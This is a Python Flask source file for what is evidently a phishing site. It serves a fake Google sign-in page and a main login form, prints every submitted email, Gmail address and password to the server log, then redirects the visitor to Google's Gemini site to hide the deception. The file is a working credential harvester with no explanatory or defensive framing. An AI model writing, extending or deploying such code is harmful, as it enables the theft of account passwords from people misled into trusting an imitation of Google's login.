from flask import Flask, render_template, request, redirect

app = Flask(__name__)

GEMINI_URL = "https://gemini.google.com"

@app.route("/")
def home():
    return render_template("index.html")

@app.route("/login", methods=["POST"])
def login():
    email = request.form.get("email")
    password = request.form.get("password")
    print(f"Main login -> Email: {email} | Password: {password}", flush=True)
    return redirect(GEMINI_URL)

@app.route("/google-signin")
def google_signin():
    return render_template("google_signin.html")

@app.route("/google-submit", methods=["POST"])
def google_submit():
    gmail = request.form.get("gmail")
    gmail_password = request.form.get("gmail_password")
    print(f"Google sign-in -> Gmail: {gmail} | Password: {gmail_password}", flush=True)
    return redirect(GEMINI_URL)

if __name__ == "__main__":
    app.run(debug=True)
